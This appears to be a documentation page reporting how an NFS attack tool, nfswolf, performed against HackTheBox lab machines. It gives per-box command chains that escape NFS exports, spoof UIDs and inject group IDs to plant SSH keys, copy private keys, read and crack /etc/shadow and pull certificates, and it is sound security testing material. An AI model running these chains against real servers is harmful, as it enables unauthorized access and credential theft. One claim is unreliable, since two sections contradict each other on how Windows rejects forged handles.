# HackTheBox results

Three NFS protocol weaknesses — [export escape](access-control/index.md) (F-2.1), [UID spoofing](identity/F-1.1-uid-gid-spoofing.md) (F-1.1), and [auxiliary GID injection](identity/F-1.3-auxiliary-group-injection.md) (F-1.3) — combine into attack chains that collapse multi-step exploitation paths into a few commands. On every writable Linux NFS export tested, nfswolf went from zero access to an SSH shell without touching any other service on the box.

The boxes below are HackTheBox machines designed as multi-step penetration testing challenges. Each has an intended path that chains together binary exploitation, web application vulnerabilities, or credential cracking before reaching a user shell. nfswolf bypasses those chains entirely when the NFS export is writable, and extracts every credential the intended path discovers when it is not.

Twelve machines were tested. Eight had NFS externally accessible; four exposed NFS only on internal networks after initial compromise and are listed at the end.

---

## Writable exports: escape → shell

On these boxes, nfswolf plants an SSH key or steals an existing private key through the escaped handle, then logs in directly. The intended path never touches NFS for initial access — it uses unrelated vulnerabilities that nfswolf makes unnecessary.

### Jail — Insane (XFS)

The intended path requires exploiting a stack buffer overflow with shellcode to land a shell as `nobody`, then creating a local user and compiling a SUID binary on the NFS share to escalate to frank.

```
nfswolf escape <target>
nfswolf shell --nfs-version 3 -u 1000 -g 1000 --allow-write <target> --handle <escaped> -c 'put key.pub /home/frank/.ssh/authorized_keys'
ssh -i key frank@<target>
```

| Result | |
|--------|-|
| Export escape | XFS inode 64 — `/opt` and `/var/nfsshare` both escaped via MOUNT v3; full mode found 7 handles from 10 seeds across 3 exports (5 confirmed rootfs) in 1m25s |
| Shell | frank (uid 1000) — planted `authorized_keys` |
| `/etc/shadow` | Not readable (shadow group hardened) |
| Findings | 12 total: 2 critical (F-2.1 × 2), 6 high, 4 low/info |

### Squashed — Easy (Ext4)

The intended path requires creating local users with matching UIDs, writing a PHP webshell to the NFS-mounted web root, catching a reverse shell, then stealing an X11 session cookie from a second NFS share and screenshotting the desktop to find the root password.

```
nfswolf escape <target>
nfswolf shell --nfs-version 3 -u 2017 -g 2017 --allow-write <target> --handle <escaped> -c 'mkdir /home/alex/.ssh'
nfswolf shell --nfs-version 3 -u 2017 -g 2017 --allow-write <target> --handle <escaped> -c 'put key.pub /home/alex/.ssh/authorized_keys'
ssh -i key alex@<target>
```

FUSE mount also tested — the escaped handle was mounted with `nfswolf mount --nfs-version 3 --handle <escaped> <target> /mnt/squashed`. Shadow file, home directories and web root were accessible through the mount as ordinary files.

| Result | |
|--------|-|
| Export escape | Ext4 inode 2 — `/home/ross` and `/var/www/html` both escaped; full mode found 14 handles from 19 seeds across 4 exports (5 confirmed rootfs) in 3m41s |
| Shell | alex (uid 2017) + ross (uid 1001) — planted `authorized_keys` |
| `/etc/shadow` | Root SHA-512 hash readable via `--aux-gids 42` (F-1.3) |
| Findings | 14 total: 4 critical, 6 high, 4 low/info |

### Clicker — Medium (Ext4)

The intended path requires exploiting a mass assignment vulnerability with newline injection for admin access, writing a PHP webshell through the admin export function, catching a reverse shell, then abusing a SetUID binary with directory traversal to read jack's SSH key.

```
nfswolf escape <target>
nfswolf shell --nfs-version 3 -u 1000 -g 1000 <target> --handle <escaped> -c 'get /home/jack/.ssh/id_rsa /tmp/jack_key'
ssh -i /tmp/jack_key jack@<target>
```

| Result | |
|--------|-|
| Export escape | Ext4 inode 2 — `/mnt/backups` escaped; full mode found 25 handles from 6 seeds across 2 exports (3 confirmed rootfs) in 1m16s |
| Shell | jack (uid 1000) — exfiltrated existing `id_rsa` (filesystem read-only, key plant not possible) |
| `/etc/shadow` | Root yescrypt hash readable via `--aux-gids 42` (F-1.3) |
| Bonus | jack is in `sudo` group; `clicker.htb_backup.zip` readable from export |
| Findings | 9 total: 2 critical (F-2.1, F-1.3), 3 high, 4 low/info |

---

## Read-only exports: escape → credential extraction

On these boxes, exports are mounted read-only (`ro` in `/etc/exports`), so nfswolf cannot plant keys or write files. The export escape still provides full filesystem read access, which extracts every credential the intended path spends multiple steps discovering. The remaining exploitation steps start from known passwords rather than blind enumeration.

### Slonik — Medium (Ext4)

The intended path uses netexec to break out of exports, reads `/etc/shadow` and `.psql_history`, cracks the service hash, tunnels through SSH to a PostgreSQL UNIX socket, and uses `COPY FROM PROGRAM` to plant a key for the postgres user.

nfswolf replaces the first half of that chain — the escape and credential extraction — in three commands:

```
nfswolf escape <target>
nfswolf shell --nfs-version 3 -u 0 -g 42 --aux-gids 42 <target> --handle <escaped> -c 'cat /etc/shadow'
nfswolf shell --nfs-version 3 -u 1337 -g 1337 <target> --handle <escaped> -c 'cat /home/service/.psql_history'
```

The PostgreSQL tunnel chain is still needed for shell access:

```
john --wordlist=rockyou.txt shadow.txt
ssh -L 5432:/var/run/postgresql/.s.PGSQL.5432 service@<target>
psql -h localhost -U postgres -c "COPY ... FROM PROGRAM 'echo key >> /var/lib/postgresql/.ssh/authorized_keys'"
ssh postgres@<target>
```

!!! note

    NFS is not externally accessible on this box — port 2049 is firewalled. The NFS path in the walkthrough requires SSH access first. The results above are from a prior test session.

| Result | |
|--------|-|
| Export escape | Ext4 inode 2 — 6 OS-ESCAPE handles |
| `/etc/shadow` | Root + service hashes via `--aux-gids 42` (F-1.3) |
| Credentials | `.psql_history` leaks DB password MD5 |
| Shell | Indirect — exports are `ro`; service user has `/bin/false` |

### Enigma — Easy (Ext4)

The intended path mounts the NFS share to find an onboarding PDF with webmail credentials, logs into Roundcube, password-sprays other accounts, finds OpenSTAManager admin credentials in email, exploits a command injection CVE, then cracks a bcrypt hash from the MySQL database to escalate to haris.

nfswolf extracts every credential that chain discovers — and more — in four commands:

```
nfswolf escape <target>
nfswolf shell --nfs-version 3 -u 0 -g 0 <target> --handle <escaped> -c 'get /srv/nfs/onboarding/New_Employee_Access.pdf /tmp/onboarding.pdf'
nfswolf shell --nfs-version 3 -u 0 -g 42 --aux-gids 42 <target> --handle <escaped> -c 'cat /etc/shadow'
john --wordlist=<(echo 'Enigma2024!') shadow.txt
```

Two of five shadow hashes crack instantly with the password from the onboarding PDF. Roundcube MySQL credentials and the DES encryption key are also readable from `config.inc.php` via the escaped handle. The web exploitation chain is still needed for shell access, but starts from known credentials.

The analyzer detected AUTH_TLS support (F-3.8, RFC 9289) on this box — the first such detection across all tested machines.

| Result | |
|--------|-|
| Export escape | Ext4 inode 2 — 3 OS-ESCAPE handles; full mode found 7 handles from 7 seeds (3 confirmed rootfs) in 1m17s |
| `/etc/shadow` | 5 yescrypt hashes via `--aux-gids 42` (F-1.3) — 2 cracked |
| Credentials | Plaintext password in onboarding PDF; Roundcube MySQL password + DES key |
| Shell | Indirect — exports are `ro` |
| Findings | 10 total: 2 critical, 3 high, 5 low/info (including F-3.8 AUTH_TLS) |

---

## Windows NFS: HMAC-signed handles, universal anonymous access

Windows NFS Server (Services for NFS / nfssvr.sys) uses 32-byte file handles containing an NTFS file reference number, the export root reference, a 6-byte volume identifier and a 10-byte HMAC signature. `nfswolf decode` now fully decodes this format. Handle signing is enabled by default and was enabled on every box tested (HTB and lab) — the HMAC is computed per-handle over the identification bytes, and modifying any field produces "Garbage arguments": the RPC-level `GARBAGE_ARGS`, not an NFS status, so Windows gives no `NFS3ERR_STALE` / `NFS3ERR_BADHANDLE` oracle. Export escape does not apply.

However, the Windows NFS authentication model has a different weakness: **all AUTH_SYS UIDs map to a single anonymous identity** (uid/gid 4294967294). UID spoofing has no effect because every UID gets the same access. Every file within each export is accessible to any network client regardless of claimed credentials. All tested exports are world-accessible (`*`), all accept AUTH_SYS, and all enable NFSv2 alongside NFSv3/v4, allowing version downgrade (F-1.6). Parent directory traversal (`..`) is pinned to the export root — Windows NFS enforces subtree isolation at the server level, blocking LOOKUPP escape.

### Remote — Easy (Windows Server)

```
nfswolf scan <target>
nfswolf shell --nfs-version 3 <target>:/site_backups -c 'll'
```

The export contains a full Umbraco CMS site backup. The intended path requires finding admin credentials in an SDF database file, cracking the SHA-1 hash, then abusing the Umbraco admin panel for RCE. nfswolf reads `Umbraco.sdf` directly from the NFS share.

NFSv4 fails on this box with `NFS4ERR_MINOR_VERS_MISMATCH` — Windows NFS requires a specific minor version. NFSv2 and NFSv3 both work.

| Result | |
|--------|-|
| Export escape | Not possible (HMAC signing enabled, per-handle validation) |
| Handle decode | MFT#89954 seq=5, vol=438098825002, HMAC=ee3c40dd5c... |
| Data access | Full `Umbraco.sdf` database with admin hash readable |
| Findings | 8 total: 4 high (F-1.6, F-7.1, F-1.1, F-3.4), 1 medium, 3 low/info (F-5.7 case-insensitive) |

### Mirage — Medium (Windows AD DC)

```
nfswolf scan <target>
nfswolf shell --nfs-version 3 <target>:/MirageReports -c 'll'
```

An Active Directory domain controller with an NFS export containing pentest report PDFs. The export is world-writable (F-4.4), allowing symlink planting.

| Result | |
|--------|-|
| Export escape | Not possible (HMAC signing enabled) |
| Data access | Pentest report PDFs readable |
| Findings | 9 total: 5 high (F-1.6, F-7.1, F-1.1, F-3.4, F-4.4), 1 medium, 3 low/info |

### Scepter — Medium (Windows AD DC)

```
nfswolf scan <target>
nfswolf shell --nfs-version 3 <target>:/helpdesk -c 'll'
```

Another AD DC. The export advertises Kerberos (`krb5`, `krb5i`, `krb5p`) alongside AUTH_SYS, triggering the mixed-auth finding F-1.7. AUTH_SYS still works, so the Kerberos protection is bypassable. The share contains PFX certificates and private keys.

| Result | |
|--------|-|
| Export escape | Not possible (HMAC signing enabled) |
| Data access | Certificates: `baker.crt`, `baker.key`, `clark.pfx`, `lewis.pfx`, `scott.pfx` |
| Findings | 7 total: 4 high (F-1.6, F-7.1, F-1.7, F-3.4), 1 medium, 2 low/info (F-5.7) |

### VulnCicada — Medium (Windows AD DC)

```
nfswolf scan <target>
nfswolf analyze <target>
nfswolf shell --nfs-version 3 <target>:/profiles -c 'll'
```

An AD DC with an NFS-exported user profile directory. Twelve subdirectories are world-writable (F-4.4), exposing AD user profile data to any host on the network. This box had the highest finding count of any tested machine.

| Result | |
|--------|-|
| Export escape | Not possible (HMAC signing enabled) |
| Data access | AD user profile directories (AppData, Desktop, Documents, etc.) |
| Findings | 20 total: 16 high (12 × F-4.4 world-writable dirs), 1 medium, 3 low/info |

---

## NFS behind firewalls

Four boxes have NFS services that are not externally accessible. NFS is part of their intended exploitation path but requires SSH or other access first.

| Box | NFS exposure | Reason |
|-----|-------------|--------|
| Fortune — Insane (OpenBSD) | Behind SSH | NFS opens after pivoting through an SSH certificate chain (HTTP/HTTPS exposed) |
| Fries — Hard (Linux) | Internal network | NFS runs on `192.168.100.0/24`, accessible after pivoting through SSH into a container (HTTP/SSH/Kerberos exposed) |
| Corporate — Hard (Linux) | Internal network | NFS behind firewall; only HTTP externally accessible |
| Slonik — Medium (Linux) | Behind SSH | Port 2049 firewalled; NFS accessible only after gaining SSH |

---

## Summary

| | Linux writable | Linux read-only | Windows |
|-|----------------|-----------------|---------|
| **Boxes** | Jail, Squashed, Clicker | Enigma (Slonik behind firewall) | Remote, Mirage, Scepter, VulnCicada |
| **Export escape** | 3/3 | 1/1 (+ Slonik prior) | 0/4 (HMAC signing blocks forgery) |
| **Shell via NFS** | 3/3 | 0/1 (credentials extracted) | N/A |
| **`/etc/shadow`** | 2/3 | 1/1 (+ Slonik prior) | N/A |
| **Sensitive data** | 3/3 | 1/1 | 4/4 |

Subcommands tested across all eight externally accessible machines: `scan`, `escape` (fast and full mode with `--all-handles`), `shell`, `analyze`, `decode`. `mount` tested on Squashed. Full escape across four Linux boxes found 53 handles from 42 seeds in under 8 minutes total.

!!! info "Limitations"

    `root_squash` blocked root-level writes on every Linux box — no box was rootable through NFS alone. All Linux boxes accepted connections from unprivileged source ports (none enforced the `secure` export option), so `--privileged-port` is not required. UID spoofing (F-1.1) depends on [AUTH_SYS](../nfs/authentication.md), which Kerberos-only exports would prevent — though Scepter showed that mixed Kerberos + AUTH_SYS still allows AUTH_SYS access (F-1.7).

!!! info "Windows NFS handle format"

    Windows NFS handles are 32 bytes (NFSv3) or 28 bytes (NFSv4.1). The NFSv3 format contains an NTFS file reference number (MFT record + sequence), the export root reference, a 6-byte volume identifier and a 10-byte HMAC signature. Handle signing is enabled by default and was enabled on every box tested — forging a handle with a modified MFT record or a zeroed/reused HMAC returns `NFS3ERR_BADHANDLE`. Parent traversal (`cd ..`) is pinned to the export root. `nfswolf decode` now fully decodes both Windows handle formats and reports signing status. UID spoofing is irrelevant: Windows NFS maps all AUTH_SYS UIDs to a single anonymous identity (uid/gid 4294967294), so every network client gets the same access regardless of claimed credentials.
